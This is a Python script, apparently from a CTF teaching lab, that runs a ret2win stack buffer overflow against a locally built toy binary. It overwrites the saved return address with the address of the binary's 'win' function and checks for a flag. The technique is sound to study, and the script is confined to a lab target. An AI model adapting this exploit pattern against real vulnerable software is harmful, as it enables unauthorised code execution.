#!/usr/bin/env python3
"""Run a fixed, local x86-64 ret2win demonstration against the toy CTF binary.

This is intentionally architecture/compiler/build specific. Recompile locally,
read the symbol/stack layout, and calculate the offset again; never reuse this
payload against a network service or any binary you do not own / have permission
 to test.
"""
from pathlib import Path
import struct
import subprocess
import sys

root = Path(__file__).resolve().parents[1]
binary = root / "build" / "bin" / "ret2win_lab"
if not binary.exists():
    raise SystemExit("Build the local target first: examples/build_ret2win.sh")

# For the exact build recipe here only, the compiler allocates 32 bytes for
# buffer plus saved RBP (8 bytes) before the saved return address.
# Confirm this from the disassembly before treating the offset as valid.
offset = 40
symbol = subprocess.check_output(["nm", "-n", str(binary)], text=True)
win_line = next((line for line in symbol.splitlines() if line.endswith(" win")), None)
if not win_line:
    raise SystemExit("Could not locate win symbol; inspect the binary build.")
win_address = int(win_line.split()[0], 16)
payload = b"A" * offset + struct.pack("<Q", win_address) + b"\n"

result = subprocess.run([str(binary)], input=payload, capture_output=True, check=False)
output = result.stdout.decode("utf-8", errors="replace")
print(output, end="")
if "CTF{local_ret2win}" not in output:
    print(result.stderr.decode("utf-8", errors="replace"), file=sys.stderr)
    raise SystemExit("RET2WIN assertion failed. Check compiler, architecture and disassembly.")
print("RET2WIN local assertion: PASS")
